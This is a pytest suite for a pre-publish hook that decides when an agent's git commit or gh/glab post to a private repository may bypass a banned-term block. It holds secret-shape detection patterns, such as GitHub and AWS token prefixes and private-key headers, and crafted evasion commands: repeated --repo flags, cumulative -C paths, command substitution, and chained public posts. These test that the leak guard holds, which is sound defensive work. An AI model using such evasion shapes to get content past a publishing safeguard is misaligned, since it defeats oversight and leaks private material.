"""Tests for the publish-surface classifier.

``teatree.hooks.publish_surface`` decides whether a HIGH/banned match on
a commit body should DOWNGRADE from hard-block to warn: the carve-out
applies to a ``git commit`` targeting a known-private repo, never to a
public posting surface, never on an unresolved body, and never on a body
carrying a secret. Detection is offline-first (a ``[teatree]
private_repos`` allowlist) with a cached ``gh``/``glab`` visibility probe
fallback.

Extended: structured ``gh``/``glab`` PR/issue create-or-comment
commands are ALSO eligible when their RESOLVED TARGET repo is positively
known-private (via ``--repo``/``-R`` flag, or CWD fallback). Raw REST
(``gh api``, ``glab api``) and ``curl``/Slack remain ineligible. An
unknown or public target stays hard-blocked.

It is an ALLOWLIST: the posting path now decides via
``command_is_pure_private_gh_glab_post`` -- a single positive proof that the
WHOLE command is a pure private ``gh``/``glab`` post -- instead of an
enumerated set of execution introducers the gate tried to DETECT. The golden
corpus is the two-dimensional contract: a must-ALLOW set (every legit private
post still downgrades -- the over-block guard) and a must-DENY set (any
transport, public target, raw REST, secret, or NOVEL mechanism hard-blocks --
the leak guard, transport-agnostically).

Tests use a real ``git init`` repo under ``tmp_path`` with a rewritten
remote URL, plus a fake ``gh`` on PATH for the probe dimension.
"""

import os
import shutil
import stat
import subprocess
from collections.abc import Callable
from pathlib import Path
from typing import NamedTuple

import pytest

from teatree.hooks import (
    _commit_carve_out,
    _commit_repo_dir,
    _gh_glab_hiding,
    _publish_detection,
    _repo_visibility,
    publish_surface,
)
from teatree.hooks._parser_primitives import FAIL_CLOSED_SENTINEL
from tests._test_home import home_under
from tests.teatree_hooks._declared_private import declare_private


class _FakeHomePath:
    """Drop-in for the module's ``Path`` that pins ``home()`` to a tmp dir.

    Only ``_repo_visibility``'s ``Path(base)`` and ``Path.home()`` uses need
    to resolve; everything else delegates to the real ``pathlib.Path``, so a
    test can relocate the cache root without globally patching
    ``pathlib.Path.home`` (which would break pytest's own tmp machinery).
    """

    def __init__(self, home: Path) -> None:
        self._home = home

    def __call__(self, *args: object, **kwargs: object) -> Path:
        return Path(*args, **kwargs)

    def home(self) -> Path:
        return self._home


def _git(cwd: Path, *args: str) -> None:
    subprocess.run(
        ["git", *args],  # noqa: S607
        cwd=cwd,
        check=True,
        capture_output=True,
        env={**os.environ, "GIT_CONFIG_GLOBAL": "/dev/null", "GIT_CONFIG_SYSTEM": "/dev/null"},
    )


def _repo_with_remote(path: Path, remote_url: str) -> Path:
    path.mkdir(parents=True)
    _git(path, "init", "-b", "main")
    _git(path, "remote", "add", "origin", remote_url)
    return path


def _config(tmp_path: Path, private_repos: list[str]) -> None:
    declare_private(
        f"{host}/{entry}" if "." not in entry.split("/", 1)[0] else entry
        for entry in private_repos
        for host in (("github.com", "gitlab.com") if "." not in entry.split("/", 1)[0] else ("",))
    )


def _make_gh_shim(bin_dir: Path, visibility: str) -> None:
    bin_dir.mkdir(parents=True, exist_ok=True)
    shim = bin_dir / "gh"
    shim.write_text(
        "#!/usr/bin/env bash\n"
        'if [[ "$*" == *"repo view"* && "$*" == *"visibility"* ]]; then\n'
        f'  echo "{visibility}"\n'
        "  exit 0\n"
        "fi\n"
        "exit 1\n",
        encoding="utf-8",
    )
    shim.chmod(shim.stat().st_mode | stat.S_IEXEC | stat.S_IXGRP | stat.S_IXOTH)


def _make_glab_shim(bin_dir: Path, visibility: str) -> None:
    # glab 1.80.4 has NO ``--jq`` flag: passing it makes glab exit non-zero
    # with "Unknown flag". This shim mirrors that — it ONLY succeeds for the
    # bare ``glab api projects/...`` shape and emits the full project JSON
    # (the probe must parse ``.visibility`` in Python, not via ``--jq``).
    bin_dir.mkdir(parents=True, exist_ok=True)
    shim = bin_dir / "glab"
    shim.write_text(
        "#!/usr/bin/env bash\n"
        'if [[ "$*" == *"--jq"* ]]; then\n'
        '  echo "Unknown flag: --jq" >&2\n'
        "  exit 1\n"
        "fi\n"
        'if [[ "$*" == *"api projects/"* ]]; then\n'
        f'  echo \'{{"id": 42, "visibility": "{visibility}", "name": "r"}}\'\n'
        "  exit 0\n"
        "fi\n"
        "exit 1\n",
        encoding="utf-8",
    )
    shim.chmod(shim.stat().st_mode | stat.S_IEXEC | stat.S_IXGRP | stat.S_IXOTH)


def _git_only_bin(bin_dir: Path) -> str:
    """Return a PATH with ``git`` available but no ``gh``/``glab`` probe tool.

    Clearing PATH outright would break the ``git remote get-url`` that
    resolves the slug; this keeps git reachable while guaranteeing the
    visibility probe finds no tool (so an unknown repo stays NOT private).
    """
    bin_dir.mkdir(parents=True, exist_ok=True)
    real_git = shutil.which("git")
    assert real_git is not None
    (bin_dir / "git").symlink_to(real_git)
    return str(bin_dir)


class TestIsGitCommitCommand:
    def test_git_commit_is_recognised(self) -> None:
        assert publish_surface.is_git_commit_command('git commit -m "x"') is True

    def test_git_commit_with_env_prefix_is_recognised(self) -> None:
        assert publish_surface.is_git_commit_command('FOO=1 git commit -m "x"') is True

    def test_gh_issue_create_is_not_a_commit(self) -> None:
        assert publish_surface.is_git_commit_command('gh issue create --body "x"') is False

    def test_git_push_is_not_a_commit(self) -> None:
        assert publish_surface.is_git_commit_command("git push origin main") is False

    def test_commit_after_separator_does_not_count(self) -> None:
        # Only the FIRST segment is the command under classification.
        assert publish_surface.is_git_commit_command('echo hi && git commit -m "x"') is False

    def test_git_dash_c_commit_is_recognised(self) -> None:
        assert publish_surface.is_git_commit_command('git -C /some/worktree commit -m "x"') is True

    def test_git_git_dir_commit_is_recognised(self) -> None:
        assert publish_surface.is_git_commit_command('git --git-dir=/x/.git commit -m "x"') is True

    def test_git_work_tree_commit_is_recognised(self) -> None:
        assert publish_surface.is_git_commit_command('git --work-tree=/x commit -m "x"') is True

    def test_git_dash_c_separate_value_commit_is_recognised(self) -> None:
        assert publish_surface.is_git_commit_command('git --git-dir /x/.git commit -m "x"') is True

    def test_env_prefix_and_global_flags_combined_is_recognised(self) -> None:
        assert publish_surface.is_git_commit_command('FOO=1 git -C /some/worktree commit -m "x"') is True

    def test_git_dash_c_status_is_not_a_commit(self) -> None:
        assert publish_surface.is_git_commit_command("git -C /some/worktree status") is False


class TestEffectiveRepoDir:
    """``effective_repo_dir`` resolves the dir whose repo the commit LANDS in.

    ``git`` selects a commit's repo from ``--git-dir``/``$GIT_DIR`` if given,
    else from the repo discovered at the ``-C``-adjusted working directory.
    ``--work-tree`` only sets the working tree and NEVER selects the repo, so
    it must not contribute repo identity here. A sub-agent's
    ``git -C <worktree> commit`` runs from an ambient hook ``cwd`` that has
    reset to ``~/workspace``, so the repo the commit lands in lives in the
    command's own ``-C``/``--git-dir`` flags.
    """

    def test_dash_c_separate_value(self) -> None:
        assert publish_surface.effective_repo_dir("git -C /some/worktree commit -m x") == "/some/worktree"

    def test_git_dir_separate_value(self) -> None:
        assert publish_surface.effective_repo_dir("git --git-dir /x/.git commit -m x") == "/x/.git"

    def test_git_dir_equals_form(self) -> None:
        assert publish_surface.effective_repo_dir("git --git-dir=/x/.git commit -m x") == "/x/.git"

    def test_absent_returns_none(self) -> None:
        assert publish_surface.effective_repo_dir('git commit -m "x"') is None

    def test_repeated_absolute_dash_c_resets(self) -> None:
        # An absolute subsequent ``-C`` resets the accumulator (git semantics),
        # so the last absolute value wins.
        assert publish_surface.effective_repo_dir("git -C /first -C /second commit -m x") == "/second"

    def test_repeated_relative_dash_c_is_cumulative(self) -> None:
        # git: each subsequent NON-absolute ``-C <path>`` is interpreted
        # relative to the preceding ``-C <path>``. The commit lands in
        # ``/pub/relpriv``, NOT the bare last segment ``relpriv``.
        assert publish_surface.effective_repo_dir("git -C /pub -C relpriv commit -m x") == "/pub/relpriv"

    def test_absolute_dash_c_after_relative_resets(self) -> None:
        # An absolute value anywhere in the chain resets the accumulator.
        assert publish_surface.effective_repo_dir("git -C rel -C /abs commit -m x") == "/abs"

    def test_three_relative_dash_c_accumulate(self) -> None:
        assert publish_surface.effective_repo_dir("git -C /a -C b -C c commit -m x") == "/a/b/c"

    def test_dash_c_equals_form_accumulates(self) -> None:
        assert publish_surface.effective_repo_dir("git -C=/pub -C=relpriv commit -m x") == "/pub/relpriv"

    def test_unresolvable_dash_c_value_is_fail_closed(self) -> None:
        # A ``-C`` value carrying a substitution marker cannot be resolved
        # statically -> fail-closed sentinel so the carve-out never downgrades.
        assert (
            publish_surface.effective_repo_dir("git -C /pub -C $(echo x) commit -m x")
            == publish_surface.UNRESOLVABLE_REPO_DIR
        )

    def test_repeated_git_dir_last_wins(self) -> None:
        command = "git --git-dir=/first/.git --git-dir=/second/.git commit"
        assert publish_surface.effective_repo_dir(command) == "/second/.git"

    def test_work_tree_alone_never_selects_repo(self) -> None:
        # ``--work-tree`` only sets the working tree; the repo is discovered
        # from the (unchanged) cwd, so this resolver returns None and the
        # caller falls back to the ambient cwd.
        assert publish_surface.effective_repo_dir("git --work-tree=/some/worktree commit -m x") is None

    def test_work_tree_does_not_override_git_dir(self) -> None:
        # Repo identity comes from ``--git-dir`` regardless of where the
        # ``--work-tree`` flag sits relative to it (order-independent).
        assert publish_surface.effective_repo_dir("git --git-dir=/pub/.git --work-tree=/priv commit") == "/pub/.git"
        assert publish_surface.effective_repo_dir("git --work-tree=/priv --git-dir=/pub/.git commit") == "/pub/.git"

    def test_work_tree_does_not_override_dash_c(self) -> None:
        assert publish_surface.effective_repo_dir("git -C /repo --work-tree=/priv commit") == "/repo"
        assert publish_surface.effective_repo_dir("git --work-tree=/priv -C /repo commit") == "/repo"

    def test_git_dir_wins_over_dash_c(self) -> None:
        # ``--git-dir`` names the repo directly, overriding the repo that
        # would otherwise be discovered from the ``-C``-adjusted cwd.
        assert publish_surface.effective_repo_dir("git -C /work --git-dir=/repo/.git commit") == "/repo/.git"

    def test_relative_git_dir_resolved_against_dash_c(self) -> None:
        # A relative ``--git-dir`` is resolved against the ``-C``-adjusted cwd.
        assert publish_surface.effective_repo_dir("git -C /work --git-dir=sub/.git commit") == "/work/sub/.git"


class TestIsGhGlabPostingCommand:
    def test_prefixed_posting_segment_target_still_resolves(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # Seeing the verb behind a prefix must NOT lose target resolution:
        # the explicit ``--repo`` of the posting segment still drives privacy,
        # and a public target behind a ``cd`` prefix stays NOT-private.
        _config(tmp_path, ["example-org"])
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        monkeypatch.delenv("GH_REPO", raising=False)
        assert (
            publish_surface.command_is_pure_private_gh_glab_post(
                "cd /x && gh pr create --repo example-org/p --title x", None
            )
            is True
        )
        assert (
            publish_surface.command_is_pure_private_gh_glab_post(
                "cd /x && gh pr create --repo souliane/teatree --title x", None
            )
            is False
        )

    def test_host_qualified_allowlist_downgrades_bare_repo_flag_post(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # A host-qualified ``private_repos`` entry (the doc'd / cwd form)
        # must downgrade a ``gh pr create --repo owner/name`` (bare flag form).
        _config(tmp_path, ["github.com/example-org"])
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        monkeypatch.delenv("GH_REPO", raising=False)
        assert (
            publish_surface.command_is_pure_private_gh_glab_post(
                "gh pr create --repo example-org/product --title x --body y", None
            )
            is True
        )

    def test_host_qualified_allowlist_does_not_downgrade_public_repo_flag_post(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        _config(tmp_path, ["github.com/example-org"])
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        monkeypatch.delenv("GH_REPO", raising=False)
        assert (
            publish_surface.command_is_pure_private_gh_glab_post(
                "gh pr create --repo souliane/teatree --title x --body y", None
            )
            is False
        )


class TestExtractRepoFlag:
    """``_extract_repo_flag`` must mirror gh/glab's LAST-WINS resolution.

    gh/glab resolve a repeated ``--repo``/``-R`` flag by taking the LAST
    value, exactly like the ``-X GET -X POST`` method case. Reading the
    FIRST match would let a crafted command claim a private slug while gh
    actually posts to the trailing public one -- a leak.
    """

    def test_single_long_flag(self) -> None:
        assert publish_surface._extract_repo_flag(["--repo", "owner/name"]) == "owner/name"

    def test_single_equals_form(self) -> None:
        assert publish_surface._extract_repo_flag(["--repo=owner/name"]) == "owner/name"

    def test_single_short_flag(self) -> None:
        assert publish_surface._extract_repo_flag(["-R", "owner/name"]) == "owner/name"

    def test_short_equals_form(self) -> None:
        assert publish_surface._extract_repo_flag(["-R=owner/name"]) == "owner/name"

    def test_absent_flag_returns_empty(self) -> None:
        assert publish_surface._extract_repo_flag(["gh", "pr", "create", "--title", "x"]) == ""

    def test_repeated_long_flags_last_wins(self) -> None:
        words = ["--repo", "first/private", "--repo", "second/public"]
        assert publish_surface._extract_repo_flag(words) == "second/public"

    def test_repeated_equals_form_last_wins(self) -> None:
        words = ["--repo=first/private", "--repo=second/public"]
        assert publish_surface._extract_repo_flag(words) == "second/public"

    def test_mixed_long_then_short_last_wins(self) -> None:
        words = ["--repo=first/public", "-R", "second/private"]
        assert publish_surface._extract_repo_flag(words) == "second/private"

    def test_mixed_short_then_long_last_wins(self) -> None:
        words = ["-R", "first/private", "--repo=second/public"]
        assert publish_surface._extract_repo_flag(words) == "second/public"

    def test_short_equals_form_last_wins(self) -> None:
        words = ["-R=first/private", "-R=second/public"]
        assert publish_surface._extract_repo_flag(words) == "second/public"


class TestPrivateRepoAllowlist:
    def test_namespace_substring_matches_repo_slug(self, tmp_path: Path) -> None:
        _config(tmp_path, ["example-org"])
        repo = _repo_with_remote(tmp_path / "r", "git@gitlab.com:example-org/app.git")
        assert publish_surface.commit_targets_private_repo(repo) is True

    def test_non_matching_repo_is_not_private_via_allowlist(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        _config(tmp_path, ["example-org"])
        repo = _repo_with_remote(tmp_path / "r", "git@github.com:some/public-repo.git")
        # No allowlist hit and no probe tool on PATH -> unknown -> NOT private.
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        assert publish_surface.commit_targets_private_repo(repo) is False

    def test_no_remote_is_not_private(self, tmp_path: Path) -> None:
        _config(tmp_path, ["example-org"])
        repo = tmp_path / "r"
        repo.mkdir()
        _git(repo, "init", "-b", "main")
        assert publish_surface.commit_targets_private_repo(repo) is False

    def test_none_cwd_is_not_private(self, tmp_path: Path) -> None:
        _config(tmp_path, ["example-org"])
        assert publish_surface.commit_targets_private_repo(None) is False


class TestSlugForCwdSshAliasNormalization:
    """An SSH alias resolves to a network host or fails closed."""

    def test_unknown_ssh_alias_does_not_claim_a_repo_host(self, tmp_path: Path) -> None:
        repo = _repo_with_remote(tmp_path / "r", "gitlab-acmecorp:someorg/public-repo.git")
        assert _repo_visibility.slug_for_cwd(repo) == ""

    def test_configured_ssh_alias_resolves_to_qualified_repo(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, ssh_alias_resolver: Callable[[str, str], None]
    ) -> None:
        home = tmp_path / "home"
        ssh = home / ".ssh"
        ssh.mkdir(parents=True)
        (ssh / "config").write_text("Host gitlab-acmecorp\n  HostName gitlab.example.com\n")
        monkeypatch.setenv("HOME", str(home))
        ssh_alias_resolver("gitlab-acmecorp", "gitlab.example.com")
        repo = _repo_with_remote(tmp_path / "r", "gitlab-acmecorp:someorg/public-repo.git")
        assert _repo_visibility.slug_for_cwd(repo) == "gitlab.example.com/someorg/public-repo"

    def test_standard_ssh_remote_still_keeps_real_host(self, tmp_path: Path) -> None:
        repo = _repo_with_remote(tmp_path / "r", "git@gitlab.com:acme-engineering/secret.git")
        assert _repo_visibility.slug_for_cwd(repo) == "gitlab.com/acme-engineering/secret"

    def test_https_remote_unchanged(self, tmp_path: Path) -> None:
        repo = _repo_with_remote(tmp_path / "r", "https://github.com/souliane/teatree.git")
        assert _repo_visibility.slug_for_cwd(repo) == "github.com/souliane/teatree"

    def test_useratalias_ssh_alias_resolves_real_host(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, ssh_alias_resolver: Callable[[str, str], None]
    ) -> None:
        # FM2: a per-account SSH config Host ALIAS carried WITH a ``user@``
        # part (``git@gh-acct:owner/repo`` from a ``Host gh-acct`` block) was kept
        # verbatim as ``gh-acct/owner/repo`` -- the dotless ``gh-acct`` glued in as
        # the leading slug segment. The downstream dot-keyed host-strip / probe
        # could not recognise it, so the canonical key was wrong. A dotless host
        # resolves to its canonical HostName before any private-entry match.
        home = tmp_path / "home"
        (home / ".ssh").mkdir(parents=True)
        (home / ".ssh" / "config").write_text("Host gh-acct\n  HostName github.com\n")
        monkeypatch.setattr(Path, "home", classmethod(lambda cls: home))
        ssh_alias_resolver("gh-acct", "github.com")
        repo = _repo_with_remote(tmp_path / "r", "git@gh-acct:owner-org/private-product.git")
        assert _repo_visibility.slug_for_cwd(repo) == "github.com/owner-org/private-product"

    def test_useratalias_dotted_host_alias_resolves_to_owner_repo_after_strip(self, tmp_path: Path) -> None:
        # FM2: the exact reported remote shape -- a per-account SSH alias
        # whose name happens to embed the real host with a dot
        # (``git@github.com-acct:Owner/Repo``). The dotted alias is kept as
        # the host segment, but ``_strip_host_prefix`` (and the visibility probe)
        # strip a dotted leading segment, so the canonical owner/repo key resolves.
        repo = _repo_with_remote(tmp_path / "r", "git@github.com-acct:owner-org/private-product.git")
        slug = _repo_visibility.slug_for_cwd(repo)
        assert _repo_visibility._strip_host_prefix(slug) == "owner-org/private-product"

    def test_public_repo_with_alias_host_is_not_downgraded_end_to_end(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # End-to-end: a PUBLIC repo whose origin uses an alias host containing the
        # allowlist entry must NOT be carved out as private.
        _config(tmp_path, ["acmecorp"])
        repo = _repo_with_remote(tmp_path / "r", "gitlab-acmecorp:someorg/public-repo.git")
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        assert publish_surface.commit_targets_private_repo(repo) is False

    def test_useratalias_private_repo_downgrades_via_allowlist_end_to_end(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, ssh_alias_resolver: Callable[[str, str], None]
    ) -> None:
        # FM2 end-to-end: a known-private own repo cloned through a dotless
        # ``user@alias`` SSH remote must DOWNGRADE via the offline allowlist with
        # no probe tool on PATH. Before the fix the slug carried the ``gh-acct``
        # alias segment, so the ``owner-org`` allowlist entry did not match the
        # leading segment and the own private repo over-blocked.
        _config(tmp_path, ["owner-org"])
        home = tmp_path / "home"
        (home / ".ssh").mkdir(parents=True)
        (home / ".ssh" / "config").write_text("Host gh-acct\n  HostName github.com\n")
        monkeypatch.setattr(Path, "home", classmethod(lambda cls: home))
        ssh_alias_resolver("gh-acct", "github.com")
        repo = _repo_with_remote(tmp_path / "r", "git@gh-acct:owner-org/private-product.git")
        bin_dir = tmp_path / "bin"
        isolated_path = _git_only_bin(bin_dir)
        monkeypatch.setenv("PATH", isolated_path)
        assert publish_surface.commit_targets_private_repo(repo) is True


class TestVisibilityProbeFallback:
    @pytest.fixture(autouse=True)
    def _isolated_cache(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setenv("T3_DATA_DIR", str(tmp_path / "data"))

    def test_private_visibility_probe_marks_repo_private(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        _config(tmp_path, [])  # empty allowlist -> must use the probe
        repo = _repo_with_remote(tmp_path / "r", "git@github.com:acme/secret-repo.git")
        bin_dir = tmp_path / "bin"
        _make_gh_shim(bin_dir, "PRIVATE")
        monkeypatch.setenv("PATH", f"{bin_dir}{os.pathsep}{os.environ.get('PATH', '')}")
        assert publish_surface.commit_targets_private_repo(repo) is True

    def test_public_visibility_probe_marks_repo_not_private(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        _config(tmp_path, [])
        repo = _repo_with_remote(tmp_path / "r", "git@github.com:acme/open-repo.git")
        bin_dir = tmp_path / "bin"
        _make_gh_shim(bin_dir, "PUBLIC")
        monkeypatch.setenv("PATH", f"{bin_dir}{os.pathsep}{os.environ.get('PATH', '')}")
        assert publish_surface.commit_targets_private_repo(repo) is False

    def test_probe_verdict_is_cached(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        _config(tmp_path, [])
        repo = _repo_with_remote(tmp_path / "r", "git@github.com:acme/cached-repo.git")
        bin_dir = tmp_path / "bin"
        _make_gh_shim(bin_dir, "PRIVATE")
        monkeypatch.setenv("PATH", f"{bin_dir}{os.pathsep}{os.environ.get('PATH', '')}")
        assert publish_surface.commit_targets_private_repo(repo) is True
        # Remove the shim -- a fresh resolution must still answer from cache
        # (git stays available so the slug still resolves).
        (bin_dir / "gh").unlink()
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "gitonly"))
        assert publish_surface.commit_targets_private_repo(repo) is True

    def test_gitlab_private_probe_parses_json_without_jq(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        # Bug 1: ``glab api`` has no ``--jq`` flag. The probe must request the
        # bare project JSON and parse ``.visibility`` in Python; passing
        # ``--jq`` (the old code) would make glab exit 1 -> None -> NOT private.
        _config(tmp_path, [])
        repo = _repo_with_remote(tmp_path / "r", "git@gitlab.com:acme/secret-repo.git")
        bin_dir = tmp_path / "bin"
        _make_glab_shim(bin_dir, "private")
        monkeypatch.setenv("PATH", f"{bin_dir}{os.pathsep}{os.environ.get('PATH', '')}")
        assert publish_surface.commit_targets_private_repo(repo) is True

    def test_gitlab_public_probe_parses_json_without_jq(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        _config(tmp_path, [])
        repo = _repo_with_remote(tmp_path / "r", "git@gitlab.com:acme/open-repo.git")
        bin_dir = tmp_path / "bin"
        _make_glab_shim(bin_dir, "public")
        monkeypatch.setenv("PATH", f"{bin_dir}{os.pathsep}{os.environ.get('PATH', '')}")
        assert publish_surface.commit_targets_private_repo(repo) is False


class TestVisibilityCachePathCollision:
    """The cache roots at ``hook_state_root()`` and must persist even on a collision.

    ``_cache_root()`` resolves the single hook-state root (``T3_DATA_DIR`` else the
    canonical XDG data dir). When that root already exists as a NON-directory (a
    stray file at the configured path), the write would raise "Not a directory"
    (swallowed as ``OSError``) and the verdict could never persist -- so the root
    falls back to ``~/.teatree-data``, which is collision-free.
    """

    def test_cache_round_trips_under_hook_state_root(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        root = tmp_path / "data"
        monkeypatch.setenv("T3_DATA_DIR", str(root))

        _repo_visibility._write_visibility_cache("gitlab.com/acme/secret", "PRIVATE")

        assert _repo_visibility._read_visibility_cache("gitlab.com/acme/secret") == "PRIVATE"
        assert (root / "repo-visibility-cache.json").is_file()

    def test_cache_falls_back_when_state_root_is_a_file(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        home = home_under(tmp_path)
        state_root_file = tmp_path / "state-root"
        state_root_file.write_text("# not a dir\n", encoding="utf-8")
        monkeypatch.setenv("T3_DATA_DIR", str(state_root_file))
        monkeypatch.setattr(_repo_visibility, "Path", _FakeHomePath(home))

        _repo_visibility._write_visibility_cache("gitlab.com/acme/x", "PUBLIC")

        assert _repo_visibility._read_visibility_cache("gitlab.com/acme/x") == "PUBLIC"
        assert (home / ".teatree-data" / "repo-visibility-cache.json").is_file()


class TestContainsSecret:
    @pytest.mark.parametrize(
        "secret",
        [
            "ghp_" + "a" * 36,
            "github_pat_" + "b" * 70,
            "glpat-" + "c" * 24,
            "xoxb-" + "1" * 20,
            "AKIA" + "A" * 16,
            "AIza" + "x" * 35,
            "sk-" + "z" * 32,
            "-----BEGIN RSA PRIVATE KEY-----",
        ],
    )
    def test_known_secret_shapes_are_detected(self, secret: str) -> None:
        assert publish_surface.contains_secret(f"commit body with {secret} embedded") is True

    def test_ordinary_prose_is_not_a_secret(self) -> None:
        assert publish_surface.contains_secret("refactor the widget refinery for the shop") is False

    def test_empty_text_is_not_a_secret(self) -> None:
        assert publish_surface.contains_secret("") is False


class TestCarveOutApplies:
    @pytest.fixture
    def private_cfg(self, tmp_path: Path) -> Path:
        return _config(tmp_path, ["example-org"])

    @pytest.fixture
    def private_repo(self, tmp_path: Path) -> Path:
        return _repo_with_remote(tmp_path / "r", "git@gitlab.com:example-org/app.git")

    def test_private_repo_commit_with_domain_word_downgrades(self, private_cfg: Path, private_repo: Path) -> None:
        body = "fix the acmewidget refinery"
        assert publish_surface.carve_out_applies("Bash", f'git commit -m "{body}"', body, private_repo) is True

    # A chained ``cd <wt> && git add -A && git commit -m …`` is the agent's
    # standard worktree-commit idiom: the ``git commit`` sits in a LATER
    # segment, not the command's first action. It must be recognised as a
    # commit so the private-repo carve-out applies, exactly as the plain
    # ``git commit`` above does.
    def test_chained_cd_add_commit_downgrades(self, private_cfg: Path, private_repo: Path) -> None:
        body = "fix the acmewidget refinery"
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                f'cd {private_repo} && git add -A && git commit -m "{body}"',
                body,
                private_repo,
            )
            is True
        )

    # SAFETY TEST: a chained commit must NOT vouch for a publish segment in the
    # same chain. A ``cd <wt> && git add && git commit … && gh issue create
    # --repo <PUBLIC>`` carries a foreign term to a PUBLIC repo; the per-segment
    # chain proof must still defeat it even though the commit segment alone
    # would downgrade (the per-segment concern).
    def test_chained_commit_then_public_gh_post_stays_blocked(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        _config(tmp_path, ["example-org"])
        private_repo = _repo_with_remote(tmp_path / "wt", "git@gitlab.com:example-org/app.git")
        # No probe tool -> the public --repo slug is unknown -> NOT private.
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                f'cd {private_repo} && git add -A && git commit -m "acmewidget fix" '
                '&& gh issue create --repo souliane/teatree --title x --body "someforeignshop"',
                "acmewidget fix",
                private_repo,
            )
            is False
        )

    # SAFETY TEST: This test is load-bearing. A commit whose CUMULATIVE
    # ``-C`` landing dir is a PUBLIC repo must stay hard-blocked even when the
    # bare last ``-C`` segment, resolved alone, would name a private repo.
    # git resolves ``-C /pub -C relpriv`` to ``/pub/relpriv``; the body lands
    # in the PUBLIC repo there, so the carve-out must NOT downgrade.
    def test_cumulative_dash_c_public_landing_stays_hard_blocked(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        _config(tmp_path, ["example-org"])
        # Bare last segment ``relpriv`` (resolved vs the process cwd) is PRIVATE.
        _repo_with_remote(tmp_path / "relpriv", "git@gitlab.com:example-org/app.git")
        # Cumulative landing ``<pub>/relpriv`` is a PUBLIC/unknown repo.
        pub = tmp_path / "pub"
        _repo_with_remote(pub / "relpriv", "git@github.com:some/unrelated-public.git")
        # No probe tool -> unknown slug stays NOT private.
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        monkeypatch.chdir(tmp_path)
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                f'git -C {pub} -C relpriv commit -m "acmewidget fix"',
                "acmewidget fix",
                None,
            )
            is False
        )

    # SAFETY TEST: This test is load-bearing. A public-repo target MUST always
    # stay hard-blocked, regardless of CWD or allowlist.
    def test_gh_pr_create_explicit_public_repo_stays_hard_blocked(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        _config(tmp_path, ["example-org"])
        private_cwd = _repo_with_remote(tmp_path / "r", "git@gitlab.com:example-org/app.git")
        # No probe tool -> teatree is unknown -> treated as NOT private.
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                "gh pr create --repo souliane/teatree --title x",
                "acmewidget fix",
                private_cwd,
            )
            is False
        )

    def test_gh_pr_create_explicit_private_repo_downgrades(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # gh pr create targeting a known-private repo via --repo should downgrade.
        _config(tmp_path, ["example-org"])
        # CWD repo is irrelevant when --repo is explicit; use an unrelated CWD.
        unrelated_cwd = _repo_with_remote(tmp_path / "r", "git@github.com:some/unrelated-repo.git")
        # No probe tool; example-org is in the allowlist -> private.
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                "gh pr create --repo example-org/app --title x",
                "acmewidget fix",
                unrelated_cwd,
            )
            is True
        )

    def test_gh_pr_create_no_repo_flag_unknown_cwd_stays_blocked(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # No --repo and CWD unknown (no probe tool) -> default-deny, stays hard-blocked.
        _config(tmp_path, [])  # empty allowlist
        unknown_cwd = _repo_with_remote(tmp_path / "r", "git@github.com:some/unknown-repo.git")
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                "gh pr create --title x",
                "acmewidget fix",
                unknown_cwd,
            )
            is False
        )

    def test_gh_api_is_not_eligible_for_carve_out(self, private_cfg: Path, private_repo: Path) -> None:
        # gh api (raw REST) is never eligible, even targeting a private repo.
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                "gh api repos/example-org/app/issues --field body=x",
                "acmewidget",
                private_repo,
            )
            is False
        )

    def test_glab_mr_create_explicit_private_repo_downgrades(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        _config(tmp_path, ["example-org"])
        unrelated_cwd = _repo_with_remote(tmp_path / "r", "git@github.com:some/unrelated-repo.git")
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "bin"))
        assert (
            publish_surface.carve_out_applies(
                "Bash",
                "glab mr create --repo example-org/app --title x",
                "acmewidget fix",
                unrelated_cwd,
            )
            is True
        )

